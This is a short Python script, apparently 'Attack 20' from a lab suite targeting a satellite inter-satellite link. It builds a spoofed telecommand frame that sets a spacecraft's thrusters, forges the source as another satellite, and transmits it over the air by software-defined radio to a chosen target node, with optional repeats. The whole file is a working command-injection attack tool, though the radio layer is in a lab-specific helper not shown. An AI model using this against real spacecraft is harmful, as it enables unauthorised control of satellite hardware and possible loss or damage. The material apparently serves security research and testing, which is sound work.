#!/usr/bin/env python3
"""Attack 20 over the air: the same ISL command, transmitted by SDR.

Builds the identical frame as 20_isl_command_bypass_usb.py and puts it on the
ISL channel. The radio transmit is lab-specific -- see _isl_rf.transmit().
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _isl_lib import (build_isl_frame, build_spp_tc,  # noqa: E402
                      ISL_NODE_SAT_A, APID_TC_SET_THRUSTER)
import _isl_rf  # noqa: E402


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--dst", default="0x0B", help="target node id")
    ap.add_argument("--repeats", type=int, default=1)
    args = ap.parse_args()

    thruster = build_spp_tc(APID_TC_SET_THRUSTER, bytes([0x00, 0xFA, 0x19]))
    frame = build_isl_frame(src=ISL_NODE_SAT_A, dst=int(args.dst, 0), ttl=4,
                            counter=0x20, flags=0, hops=[ISL_NODE_SAT_A],
                            spp=thruster)
    _isl_rf.transmit(frame, repeats=args.repeats)
    print(f"[+] transmitted SET_THRUSTER over ISL ({len(frame)} B)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
